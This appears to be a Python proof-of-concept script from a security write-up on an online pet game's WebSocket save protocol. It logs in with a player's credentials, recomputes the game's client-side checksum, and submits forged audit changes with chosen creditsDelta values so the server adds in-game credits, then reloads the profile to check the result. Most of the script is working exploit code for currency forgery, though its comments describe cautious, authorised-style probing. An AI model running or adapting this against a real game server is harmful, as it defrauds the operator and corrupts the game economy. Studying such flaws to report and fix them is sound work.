"""Audit-change forging test.

Declared `credits` is ignored by the server (it keeps its own value and reports
`stored - declared` back over EVT_SERVER 114). The economy's real input is
`auditChanges[].creditsDelta`, which the server moves credits by.

This probes that path with small deltas, well under the 302 threshold the user
pointed at.

Checksum is a plain secretless rolling CRC (RpcChecksum): both the whole-save
checksum and each change's `csum` byte are fully derivable client-side.
"""
import asyncio, os, ssl, sys, uuid
from dataclasses import dataclass
from save_codec import W, R, for_save, write_user_save
from save_codec import SAVE_COUNTERS, AUDIT_FIELDS as CK_FIELDS, USER_FIELDS, csum, POLY, SEED
from load_codec import decode_load

# --- target ------------------------------------------------------------------
# The host is deliberately not written down anywhere in this repository. Set
# GAME_HOST to the game origin (https://example.com) and every tool derives
# the WebSocket URL and Origin header from it. Keeping the name out of the tree
# is the point: this is a security write-up, not an advertisement, and the
# tooling is written against the protocol rather than against one server.
#
# Resolution order mirrors the credentials: process environment, then .env.
# This is lazy on purpose. Resolving at import would need ENV_PATH and
# read_env_file before they are defined further down this module, which is a
# NameError at import rather than a useful message.
_ORIGIN_CACHE = None


def target_origin():
    global _ORIGIN_CACHE
    if _ORIGIN_CACHE:
        return _ORIGIN_CACHE
    val = (os.environ.get("GAME_HOST") or "").strip()
    if not val:
        val = (read_env_file(ENV_PATH).get("GAME_HOST") or "").strip()
    if not val:
        raise SystemExit(
            "GAME_HOST is not set. Point it at the game origin you are "
            "testing, e.g.\n\n"
            "    export GAME_HOST=https://example.com\n\n"
            "or add GAME_HOST=... to .env. The WebSocket URL and Origin "
            "header are derived from it.")
    _ORIGIN_CACHE = val.rstrip("/")
    return _ORIGIN_CACHE


# Client version string the server expects in MSG_INIT / MSG_LOGIN. Not a host
# name, so it stays here; override with GAME_VER if a build needs it.
VER = (os.environ.get("GAME_VER") or "").strip() or "petsociety-godot+premi+tiro1n"

MSG_INIT, MSG_LOAD, MSG_LOGIN, MSG_BATCH, MSG_SAVE = 1, 20, 120, 255, 23

# --- credentials -------------------------------------------------------------
# Secrets are not source. Resolution order, first hit wins:
#
#   1. process environment: GAME_USER, GAME_TOKEN, GAME_DEVICE
#   2. .env at the repo root (parsed here; no python-dotenv dependency)
#   3. nothing -> hard stop with instructions, never a silent None
#
# Before this existed the token was a module constant, so a missing value
# travelled all the way into the MSG_LOGIN frame as `None` and came back as an
# opaque server refusal. Now it fails at the connect site with a message that
# says what to edit. Callers use `credentials()`; `A.TOKEN` still resolves
# lazily via __getattr__ for code that has not been migrated yet.

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
ENV_PATH = os.path.join(ROOT, ".env")
ENV_EXAMPLE_PATH = os.path.join(ROOT, ".env.example")

# Values that were hardcoded here until now. Deliberately blank: if one of them
# is non-empty in your checkout (old branch, reverted patch, a paste out of git
# history) credentials() refuses to use it and says so. Refilling this block
# puts the credential back into source control, which is the bug, not the fix.
LEGACY_USER = ""
LEGACY_TOKEN = ""
LEGACY_DEVICE = ""

_REQUIRED = ("user", "token")
_OPTIONAL = ("device",)


class CredentialsMissing(SystemExit):
    """A required credential is absent.

    Subclasses SystemExit, so an uncaught raise exits 1 with a readable
    message instead of a traceback ending in a websocket AttributeError.
    """


@dataclass(frozen=True)
class Credentials:
    user: str
    token: str
    device: str

    def __repr__(self):
        # Never let a token reach a log just because someone printed the object.
        return (f"Credentials(user={self.user!r}, "
                f"token=<redacted {len(self.token)} chars>, device={self.device!r})")


_CACHE = None
_LEGACY_WARNED = set()


def read_env_file(path=ENV_PATH):
    """Parse KEY=VALUE lines from `path`. A missing file yields {}."""
    try:
        with open(path, "r", encoding="utf-8") as fh:
            lines = fh.readlines()
    except FileNotFoundError:
        return {}
    except OSError as e:
        print(f"[creds] cannot read {path}: {e}", file=sys.stderr)
        return {}
    out = {}
    for n, line in enumerate(lines, 1):
        s = line.strip()
        if not s or s.startswith("#"):
            continue
        if s.startswith("export "):
            s = s[len("export "):].strip()
        if "=" not in s:
            print(f"[creds] {path}:{n}: ignoring line without '='", file=sys.stderr)
            continue
        key, val = s.split("=", 1)
        val = val.strip()
        if len(val) >= 2 and val[0] == val[-1] and val[0] in "'\"":
            val = val[1:-1]
        elif " #" in val:
            val = val.split(" #", 1)[0].rstrip()
        out[key.strip()] = val
    return out


def _missing_message(var, extra=""):
    lines = [
        f"{var} is not set -- copy .env.example to .env and fill it in:",
        "",
        f"    cp {ENV_EXAMPLE_PATH} {ENV_PATH}",
        f"    $EDITOR {ENV_PATH}",
        "",
        "Or export it for this shell only:",
        "",
        f"    export {var}=<value>",
        "",
        f"Looked in the process environment, then {ENV_PATH}.",
    ]
    if extra:
        lines += ["", extra]
    return "\n".join(lines)


def _warn_legacy(name):
    """Loudly flag a hardcoded credential left behind in this file."""
    if name in _LEGACY_WARNED:
        return
    _LEGACY_WARNED.add(name)
    print(
        f"\n!! STALE HARDCODED CREDENTIAL: LEGACY_{name.upper()} in {__file__}\n"
        f"!! is not empty, and it is NOT what this run uses.\n"
        f"!! Put the value in {ENV_PATH} as GAME_{name.upper()}"
        f" and blank the constant.\n",
        file=sys.stderr)


def credentials(refresh=False):
    """Resolve user/token/device from the environment, then .env.

    Cached after the first success. Raises CredentialsMissing for a missing
    token or user; generates an opaque device id when that one is unset, since
    the server treats it as an unvalidated session tag.
    """
    global _CACHE
    if _CACHE is not None and not refresh:
        return _CACHE

    file_vals = read_env_file(ENV_PATH)
    resolved = {}
    for name in _REQUIRED + _OPTIONAL:
        var = f"GAME_{name.upper()}"
        val = (os.environ.get(var) or "").strip()
        if not val:
            val = (file_vals.get(var) or "").strip()
        if val:
            resolved[name] = val

        legacy = globals().get(f"LEGACY_{name.upper()}", "")
        if legacy:
            _warn_legacy(name)
            if not val:
                raise CredentialsMissing(_missing_message(
                    var,
                    f"Refused to fall back to the stale hardcoded "
                    f"LEGACY_{name.upper()} in {__file__}. Delete it and use .env."))

    for name in _REQUIRED:
        if name not in resolved:
            raise CredentialsMissing(_missing_message(f"GAME_{name.upper()}"))

    if "device" not in resolved:
        resolved["device"] = uuid.uuid4().hex
        print(f"[creds] GAME_DEVICE unset; generated {resolved['device']} "
              f"for this run (set it in .env to keep one device id).",
              file=sys.stderr)

    _CACHE = Credentials(resolved["user"], resolved["token"], resolved["device"])
    return _CACHE


USER_AGENT = (
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36")


def __getattr__(name):
    """Lazy shim for the module constants USER / TOKEN / DEVICE / HOST / HDRS.

    Module-level __getattr__ runs only when normal lookup fails, so importing
    this module needs neither a credential nor a target host; both resolve where
    they are used (the connect site). A script that only wants the codecs can
    therefore be imported offline. New code should call credentials() and
    target_origin().
    """
    if name in ("USER", "TOKEN", "DEVICE"):
        return getattr(credentials(), name.lower())
    if name == "ORIGIN":
        return target_origin()
    if name == "HOST":
        o = target_origin()
        return o.replace("https://", "wss://").replace("http://", "ws://") + "/ws?s=1"
    if name == "HDRS":
        return {"Origin": target_origin(), "User-Agent": USER_AGENT}
    raise AttributeError(f"module {__name__!r} has no attribute {name!r}")

# wire order + type from rpc_types.gd AUDIT_FIELDS
WIRE = [("action","u8"), ("newCredits","u31"), ("newRecyclePoints","u31"),
        ("newStickerPoints","u31"), ("creditsDelta","i32"), ("token","s"),
        ("newItemId","i32"), ("itemId","i32"), ("itemHash","u32"),
        ("active","b"), ("roomIndex","u31"), ("positionX","i32"),
        ("positionY","i32"), ("positionZ","i32"), ("createTime","d"),
        ("containedItem","u32"), ("containedType","u31"),
        ("containedAmount","u31"), ("sender","uid"), ("message","s"),
        ("accompanyingItemId","i32"), ("csum","u8")]

OPEN_COINS = 5


def envelope(mt, body=b"", session="", req_id=1):
    w = W(); w.u8(1).uvar(req_id).u8(mt).s(session)
    return w.out() + body


def parse_frame(d):
    r = R(d); enc = r.u8()
    rid = r.uvar() if enc == 1 else -1
    mt = r.u8()
    return {"req": rid, "type": mt, "body": r.rest()}


def nz(d, k, dv=0):
    """Return d[k] or dv, tolerating the u32 bit on values > 2^31."""
    v = d.get(k, dv)
    if isinstance(v, int) and v & 0x80000000 and v > 0x7FFFFFFF:
        return v & 0x7FFFFFFF
    return v


def audit_batches(user, save_version, changes):
    """Build the audit-batch array and return (bytes, final_checksum)."""
    acc = SEED
    for key, nbits in USER_FIELDS:
        acc = csum(acc, nz(user, key), nbits)
    out = W()
    out.u31(len(changes) and 1 or 0) if False else None
    # array of batches
    out.u31(1)
    out.u31(save_version)
    out.u31(len(changes))
    for c in changes:
        for key, nb in CK_FIELDS:
            acc = csum(acc, int(c.get(key, 0)) & 0xFFFFFFFF, nb)
        c["csum"] = acc & 0xFF
        for name, kind in WIRE:
            v = c.get(name, 0)
            if kind == "u8": out.u8(int(v) & 0xFF)
            elif kind == "u31": out.u31(int(v) & 0x7FFFFFFF)
            elif kind == "u32": out.uvar(int(v) & 0xFFFFFFFF)
            elif kind == "i32": out.i32(int(v))
            elif kind == "s": out.s(str(v))
            elif kind == "b": out.boolean(bool(v))
            elif kind == "d": out.u31(int(v))
            elif kind == "uid": out.uid(v or {})
        acc = csum(acc, save_version, 32)
    out.u31(0)  # visitedUids
    return out.out(), acc


def save_body(user, credits, batches_bytes, final_acc):
    u = dict(user); u["credits"] = credits
    w = W(); write_user_save(w, u)
    w.raw(final_acc.to_bytes(4, "big"))
    w.raw(batches_bytes)
    return w.out()


def batch_body(sb):
    w = W(); w.u8(1).uvar(1).u8(MSG_SAVE).uvar(len(sb)).raw(sb)
    return w.out()


async def main(combos, include_item):
    import websockets
    async with websockets.connect(HOST, ssl=ssl.create_default_context(),
                                  max_size=None,
                                  additional_headers=dict(HDRS)) as ws:
        rid = [0]
        async def call(mt, body=b"", sid=""):
            rid[0] += 1
            await ws.send(envelope(mt, body, sid, rid[0]))
            while True:
                try:
                    f = parse_frame(await asyncio.wait_for(ws.recv(), 25))
                except asyncio.TimeoutError:
                    return b""
                if f["req"] == rid[0] and f["type"] == mt:
                    return f["body"]
                if f["type"] == 114 and f["body"]:
                    print(f"    << EVT_SERVER 114: {f['body'][2:].decode('utf8','replace')!r}")

        creds = credentials()
        b = await call(MSG_INIT, W().s(VER).s(
            f"device={creds.device}&route=1&queue=1").out())
        sid = R(b).s()
        b = await call(MSG_LOGIN,
                       W().s(creds.user).s(creds.token).s(VER).u8(1).out(), sid)
        r = R(b); st = r.u31(); ns = r.s()
        if ns: sid = ns
        print(f"[login] status={st}")

        async def truth(tag):
            d = decode_load(await call(MSG_LOAD, b"", sid))
            u = d.get("user", {})
            print(f"  [{tag}] credits={u.get('credits')}")
            return d, u

        d, user = await truth("before")
        if "user" not in d:
            print("no profile"); return

        # pick a real owned item to reference, if the action needs one
        ref = None
        if include_item and user.get("_items"):
            ref = user["_items"][0]
            print(f"  ref item id={ref['item_id']} hash={ref['item_hash']}")

        ver = 1
        for action, delta in combos:
            print(f"\n=== audit change: action={action} creditsDelta={delta:+} ===")
            c = {"action": action, "creditsDelta": delta}
            if ref is not None:
                c["itemId"] = ref["item_id"]
                c["itemHash"] = ref["item_hash"]
            target = user["credits"] + delta
            if target < 0: target = 0
            try:
                bb, acc = audit_batches(user, ver, [c])
            except ValueError as e:
                print(f"  encoding refused: {e}"); continue
            sb = save_body(user, target, bb, acc)
            print(f"  save body {len(sb)}B, declared credits={target}")
            resp = await call(MSG_BATCH, batch_body(sb), sid)
            if not resp:
                print("  no response"); ver += 1
                d, user = await truth("resync"); continue
            rr = R(resp); count = rr.uvar()
            for _ in range(count):
                stype = rr.u8(); blen = rr.uvar()
                blob = rr.d[rr.p:rr.p + blen]; rr.p += blen
                if stype == 0xFF:
                    print("  -> ERROR_RESPONSE"); continue
                if blen >= 2:
                    code = R(blob).u31()
                    print(f"  -> save status={code}"
                          + ("  (OK)" if code == 1000 else ""))
                else:
                    print(f"  -> sub type={stype} empty")
            ver += 1
            d, user = await truth("after")

# action, deltas
if __name__ == "__main__":
    combos = []
    for a in sys.argv[1:]:
        if ":" in a:
            k, v = a.split(":"); combos.append((int(k), int(v)))
    if not combos: combos = [(OPEN_COINS, 50)]
    asyncio.run(main(combos, False))
